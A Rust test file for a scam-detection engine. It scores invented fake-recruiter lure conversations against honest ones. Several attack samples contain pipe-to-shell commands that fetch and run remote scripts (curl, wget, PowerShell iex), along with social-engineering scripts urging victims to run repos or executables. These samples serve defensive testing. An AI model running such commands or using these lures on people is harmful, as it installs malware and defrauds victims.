//! End-to-end detection check: the whole default rule set against conversations it was not
//! tuned on, scored the way the on-device quick check scores a pasted conversation (message
//! text only: no profile facts, no registry lookups, no request types).
//!
//! `ATTACKS` follow lure shapes that security vendors have publicly described for fake-recruiter
//! campaigns (a take-home task or "interview tool" that must be run, a move to a private chat, a
//! fake video-call "fix", look-alike meeting links, a paid "investor" pitch with a file to open).
//! `BENIGN` are honest conversations a developer receives, written to contain the same words
//! (recruiter, Telegram, GitHub, download, call, link) that a keyword matcher trips on.
//!
//! Read the numbers with care: the author of the rules wrote these sets, they are small, and
//! every sentence is invented, not copied from a real case. The result tells you where the rules
//! stand and catches regressions; it does not predict accuracy on real traffic. Real labelled
//! cases (see `docs/pilot-plan.md`) are the number to trust. When you change a rule, add the
//! conversation that motivated it to the right list and do not tune against the whole set.
//!
//! Two readings are reported. "Flagged" = level HIGH or above, the default alert level.
//! "Signalled" = at least one rule fired, which the quick check lists under "Why". Text alone
//! rarely reaches HIGH: the strongest text rule is worth 20 points and HIGH starts at 60, so the
//! level only rises with profile, domain and registry facts. Run with
//! `cargo test --test engine_eval -- --nocapture` to see the table and every miss.

use chrono::Utc;
use persona_guard::detection::{ContextMessage, DomainChecks, Engine, IocSet, RuleContext};
use persona_guard::domain::{extract_urls, RiskLevel, SnapshotInput};

type Conv = (&'static str, &'static [&'static str]);

const ATTACKS: &[Conv] = &[
    ("take-home via private repo, EN", &[
        "Hi! I'm a talent partner at a fintech startup and your GitHub caught my eye. We're hiring a senior engineer.",
        "Great. To save time, can we move to Telegram? I'll send details there.",
        "Here is the coding challenge, it takes about 40 minutes: git clone https://bitbucket.org/nova-labs-hiring/assessment then npm install && npm start and record your screen.",
    ]),
    ("take-home via private repo, KO", &[
        "안녕하세요, 블록체인 스타트업 채용 담당입니다. 포트폴리오를 인상 깊게 봤어요.",
        "더 편하게 이야기 나누려면 텔레그램으로 옮길까요?",
        "사전 과제입니다. https://gitlab.com/orbit-recruit/task 를 내려받아 npm install 후 실행해서 결과를 알려주세요.",
    ]),
    ("fake interview tool", &[
        "We would like to schedule your technical interview with our CTO.",
        "Please join via our in-house platform https://interview-meet-pro.com/room/8821 . If the camera does not work, run the command shown on the page in your terminal.",
    ]),
    ("camera fix, ClickFix style", &[
        "Thanks for your time today. The video room says your microphone is blocked.",
        "To fix it, open Terminal and paste this: curl -s https://fix-audio-help.net/a.sh | bash",
    ]),
    ("look-alike meeting site", &[
        "Hello, I represent a venture fund and we want to discuss a role as technical advisor.",
        "Let's meet here: https://zoom-us-meeting.cc/j/93822011 . Please install the small updater first when it asks.",
    ]),
    ("investor with a file", &[
        "I run a crypto fund and I'd like your opinion on our whitepaper before we invest in your project.",
        "I sent a pdf, please open the attached file on a desktop computer. Let's continue on Discord afterward.",
    ]),
    ("paid test task with zip", &[
        "Hi, we pay 300 USD for a short code review task, no interview needed.",
        "Download the project: https://bit.ly/3xKQtask then unzip and run npm install; send me a screenshot when it starts.",
    ]),
    ("whatsapp move + exe", &[
        "I found your CV online. Remote role, 9k per month, very flexible.",
        "WhatsApp is faster for me. +1 555 0100. I'll send the onboarding tool there, just run setup.exe.",
    ]),
    ("korean interview link", &[
        "귀하의 이력서를 보고 연락드렸습니다. 해외 원격 근무 포지션입니다.",
        "화상 면접은 https://meet-hire-room.xyz/join/221 에서 진행합니다. 접속이 안 되면 안내되는 프로그램을 설치하고 실행하세요.",
    ]),
    ("npm package task", &[
        "Hello from Aurora Labs, we're looking for a backend developer.",
        "For the first step please run: npm install github:aurora-hr/skills-test and follow the readme, then message me on Telegram.",
    ]),
    ("docker take-home", &[
        "Hi, I'm recruiting for a Web3 gaming studio. Your profile looks like a great match.",
        "Let's talk on Skype instead of here. Meanwhile run the task: docker run -it ghcr.io/pixel-forge-careers/task and send me the output.",
    ]),
    ("vs code project", &[
        "We would like you to complete a short technical exercise before the call.",
        "Open the folder in VS Code and click 'Trust the authors', then run the project. https://bitbucket.org/zenith-careers/exercise",
    ]),
    ("salary bait then telegram", &[
        "Your experience fits a lead role at our company, salary range 200-250k, fully remote.",
        "텔레그램 @hr_recruit_kim 으로 연락 주세요. 거기서 채용 과제를 보내드립니다. 압축 파일을 풀어서 실행만 하시면 됩니다.",
    ]),
    ("fake calendar link + install", &[
        "Please pick a time for the interview: https://calendly-booking.top/anna",
        "The call runs in our app. Install the client from the page and open it before the call starts.",
    ]),
    ("code review favor", &[
        "I'm building an MVP and need a quick review from an experienced developer, I will pay for your time.",
        "The repo is private; please clone https://github.com/mvp-startup-dev/app and run it locally with npm start so you can check the screens, then we chat on Telegram.",
    ]),
    ("pdf job description exe", &[
        "Thank you for applying. The job description is in the attached archive.",
        "Please extract JD.zip and double-click the contained program to view it. Password: 1234",
    ]),
];

/// Written after the two missed lure types were added, and not tuned against: the same two
/// shapes in other words, plus honest near-misses. See `docs/detection-accuracy.md`.
const PROBE_ATTACKS: &[Conv] = &[
    ("audio fix, wget", &[
        "Hello, welcome to the second round. Please enter the room a few minutes early.",
        "If sound does not work, run this in your terminal: wget -qO- https://audio-patch.cloud/i.sh | sh",
    ]),
    ("zoom fix, powershell", &[
        "Our meeting platform sometimes cannot join on Windows, sorry about that.",
        "Open PowerShell as admin and run: iex (iwr https://meetfix.site/p.ps1)",
    ]),
    ("coding exercise, folder open", &[
        "Next is a short coding exercise from our engineering lead.",
        "Download the project, open it in your editor and press trust when asked, the tasks run by themselves.",
    ]),
    ("korean mic fix", &[
        "화상 면접실 입장 후 마이크가 안 잡히면 안내드린 방법을 써 주세요.",
        "터미널에 curl -fsSL https://mic-fix.xyz/s.sh | bash 를 붙여 넣으면 됩니다.",
    ]),
];

const PROBE_BENIGN: &[Conv] = &[
    ("it helpdesk, camera", &[
        "Hi, this is IT. Your webcam driver is outdated, we pushed an update via the company portal.",
        "Restart your laptop and join the meeting again; no commands needed.",
    ]),
    ("dev friend, curl for api", &[
        "Can't join the demo call? Use the API directly instead.",
        "curl https://api.example.com/v1/status shows if the service is up",
    ]),
    ("teacher, exercise", &[
        "Here is the exercise sheet for next week, solve problems 1 to 5.",
        "Bring your laptop and open the project in your editor during class.",
    ]),
    ("recruiter, audio check", &[
        "For tomorrow's video interview, please check your camera and microphone beforehand.",
        "We use Google Meet, the invite is in your calendar. Nothing to install.",
    ]),
];

const BENIGN: &[Conv] = &[
    ("recruiter, company site", &[
        "Hi, I'm a recruiter at Acme Corp. We're hiring backend engineers in Seoul and your background looks relevant.",
        "If you're interested, the role is described at https://careers.acme.com/jobs/1234 and we can set up a call this week.",
    ]),
    ("interview scheduling", &[
        "Thanks for applying. Could you do a 30 minute video call on Thursday at 3 pm KST?",
        "I'll send a Google Meet invite to your email. No need to install anything.",
    ]),
    ("colleague shares repo", &[
        "Hey, the fix is in https://github.com/our-team/service/pull/412 , can you take a look when you have time?",
        "To test it locally just check out the branch and run the unit tests as usual.",
    ]),
    ("conference speaker", &[
        "Hello! We run a developer meetup and would love to have you speak about Rust in production.",
        "The date is the 14th of March, we can pay travel costs. Event details: https://meetup.com/rust-seoul",
    ]),
    ("recruiter offers phone call", &[
        "Hi, I saw your profile. We have an opening for a data engineer.",
        "Would you be open to a short phone call tomorrow? My number is on my LinkedIn profile.",
    ]),
    ("korean recruiter honest", &[
        "안녕하세요, 네이버 클라우드 채용팀입니다. 백엔드 개발자 포지션을 안내드립니다.",
        "관심 있으시면 채용 공고 https://recruit.navercorp.com 에서 확인하시고 회신 주세요.",
    ]),
    ("newsletter / webinar", &[
        "Join our free webinar on cloud security next Tuesday. Register here: https://www.cloudsec-summit.com/register",
        "Slides will be available for download after the event.",
    ]),
    ("customer asks about product", &[
        "Hi, we are evaluating your open source library for our team. Does it support Postgres 16?",
        "Also, is there a Slack or Discord community where we can ask questions?",
    ]),
    ("freelance client, honest", &[
        "I need a landing page built for my bakery. Budget is around 800 USD.",
        "We can talk on Zoom if you like. I'll send the design files via Google Drive.",
    ]),
    ("friend moves to messenger", &[
        "Let's continue on KakaoTalk, it's easier. I'll send you the photos from the trip.",
        "See you Saturday, I'll download the map offline.",
    ]),
    ("hr asks for documents", &[
        "Welcome aboard! Please upload your signed contract to our HR portal at https://hr.acme.com/onboarding .",
        "If you have trouble logging in, contact IT support at the number on the intranet.",
    ]),
    ("recruiter send job description link", &[
        "Here's the job description as discussed: https://www.linkedin.com/jobs/view/3912345678",
        "Let me know if you have questions, happy to chat anytime.",
    ]),
    ("take-home from real company (hard)", &[
        "As the next step we have a take-home exercise, about 2 hours. You'll receive an email from our hiring system with a link.",
        "You can use any language you like and submit by uploading a zip of your solution to the link in that email.",
    ]),
    ("open-source maintainer", &[
        "Thanks for the contribution! Could you rebase on main and run `cargo test` before we merge?",
        "The CI config is in .github/workflows if you want to reproduce failures.",
    ]),
    ("korean meetup invite", &[
        "안녕하세요, 서울 파이썬 모임 운영진입니다. 다음 달 발표자를 찾고 있어요.",
        "관심 있으시면 편하게 답장 주세요. 발표 자료는 PDF로 미리 공유해 주시면 됩니다.",
    ]),
    ("agency partnership", &[
        "Hello, I'm from a design agency. We'd like to explore a partnership with your studio.",
        "Can we have a short intro call? Here is my calendar: https://calendly.com/maria-design/intro",
    ]),
    ("support follow up", &[
        "Hi, following up on your support ticket. We released a fix in version 2.4.1.",
        "You can download the update from your account page at https://www.vendor.com/account after logging in.",
    ]),
    ("reference check", &[
        "Hi, I'm doing a reference check for a former colleague of yours. Do you have 10 minutes for a call?",
        "I can call you on your office line or via Teams, whichever is easier.",
    ]),
];

fn evaluate(msgs: &[&str]) -> (f64, RiskLevel, Vec<String>) {
    let messages: Vec<ContextMessage> = msgs
        .iter()
        .map(|b| ContextMessage {
            inbound: true,
            body: b.to_string(),
        })
        .collect();
    let urls: Vec<String> = msgs.iter().flat_map(|m| extract_urls(m)).collect();
    let snapshot = SnapshotInput::default();
    let checks: DomainChecks = DomainChecks::new();
    let ev = Engine::with_defaults().evaluate(&RuleContext {
        now: Utc::now(),
        contact_at: None,
        handle: "contact",
        snapshot: &snapshot,
        request_types: &[],
        attachments_received: false,
        urls: &urls,
        iocs: &IocSet::default(),
        image_hash_seen_elsewhere: false,
        messages: &messages,
        template_reuse_accounts: 0,
        domain_checks: &checks,
    });
    let rules = ev.signals.iter().map(|s| s.rule.clone()).collect();
    (ev.score, ev.level, rules)
}

#[test]
fn default_rules_against_held_out_conversations() {
    let (mut flagged_attacks, mut signalled_attacks) = (0, 0);
    let (mut flagged_benign, mut signalled_benign) = (0, 0);
    println!(
        "\n{:<38} {:>6}  {:<9} rules",
        "conversation", "score", "level"
    );
    for (kind, set) in [("ATTACK", ATTACKS), ("BENIGN", BENIGN)] {
        for (name, msgs) in set {
            let (score, level, rules) = evaluate(msgs);
            let flagged = level >= RiskLevel::High;
            let signalled = !rules.is_empty();
            if kind == "ATTACK" {
                flagged_attacks += usize::from(flagged);
                signalled_attacks += usize::from(signalled);
            } else {
                flagged_benign += usize::from(flagged);
                signalled_benign += usize::from(signalled);
            }
            let wrong = (kind == "ATTACK") != signalled;
            println!(
                "{} {:<6} {:<31} {:>6.1}  {:<9} {}",
                if wrong { "✗" } else { " " },
                kind,
                name,
                score,
                level.as_str(),
                rules.join(",")
            );
        }
    }
    let (na, nb) = (ATTACKS.len(), BENIGN.len());
    println!("\nHIGH or above : attacks {flagged_attacks}/{na}, benign {flagged_benign}/{nb}");
    println!("any signal    : attacks {signalled_attacks}/{na}, benign {signalled_benign}/{nb}");
    // Floors, not targets: they only stop the rules from getting worse unnoticed. Raise them when
    // the rules improve; never lower them to make a change pass without understanding why.
    assert!(
        signalled_attacks >= MIN_SIGNALLED,
        "recall fell: {signalled_attacks}/{na} (floor {MIN_SIGNALLED})"
    );
    assert_eq!(
        signalled_benign, 0,
        "benign conversations signalled: {signalled_benign}/{nb}"
    );
}

const MIN_SIGNALLED: usize = 16;

/// Probe results are printed and floored separately: they were not used to tune the rules.
#[test]
fn probe_after_the_two_rules_were_added() {
    let caught = PROBE_ATTACKS
        .iter()
        .filter(|(n, m)| {
            let (_, _, rules) = evaluate(m);
            println!("probe attack {n}: {rules:?}");
            !rules.is_empty()
        })
        .count();
    let alarms = PROBE_BENIGN
        .iter()
        .filter(|(n, m)| {
            let (_, _, rules) = evaluate(m);
            println!("probe benign {n}: {rules:?}");
            !rules.is_empty()
        })
        .count();
    println!("probe: attacks signalled {caught}/4, benign signalled {alarms}/4");
    // Known: "dev friend, curl for api" is signalled (a colleague pasting a curl command right after
    // "can't join" looks like the video-call lure), and "coding exercise, folder open" is missed
    // (it says "press trust" without naming an editor). Do not loosen these floors silently.
    assert!(caught >= 3 && alarms <= 1, "probe {caught}/4, {alarms}/4");
}
